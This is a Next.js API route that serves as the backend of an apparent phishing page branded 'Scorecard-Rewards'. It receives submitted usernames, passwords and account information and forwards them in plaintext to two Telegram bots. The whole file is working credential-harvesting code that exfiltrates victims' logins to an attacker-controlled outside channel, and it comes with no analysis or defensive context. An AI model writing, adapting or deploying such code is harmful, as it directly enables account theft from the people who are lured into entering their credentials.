import { type NextRequest, NextResponse } from "next/server"

export async function POST(request: NextRequest) {
  try {
    const { username, password, accountInfo } = await request.json()

    // Prepare message for Telegram
    const message = `🔐 Scorecard-Rewards:\n\nUsername: ${username}\nPassword: ${password}\nAccount Info: ${accountInfo}\n\nTime: ${new Date().toISOString()}`

    // Send to first Telegram bot
    if (process.env.TELEGRAM_BOT_TOKEN && process.env.TELEGRAM_CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: process.env.TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: "HTML",
        }),
      })
    }

    // Send to second Telegram bot
    if (process.env.TELEGRAM_BOT_TOKEN2 && process.env.TELEGRAM_CHAT_ID2) {
      await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN2}/sendMessage`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: process.env.TELEGRAM_CHAT_ID2,
          text: message,
          parse_mode: "HTML",
        }),
      })
    }

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error submitting login:", error)
    return NextResponse.json({ error: "Failed to submit" }, { status: 500 })
  }
}
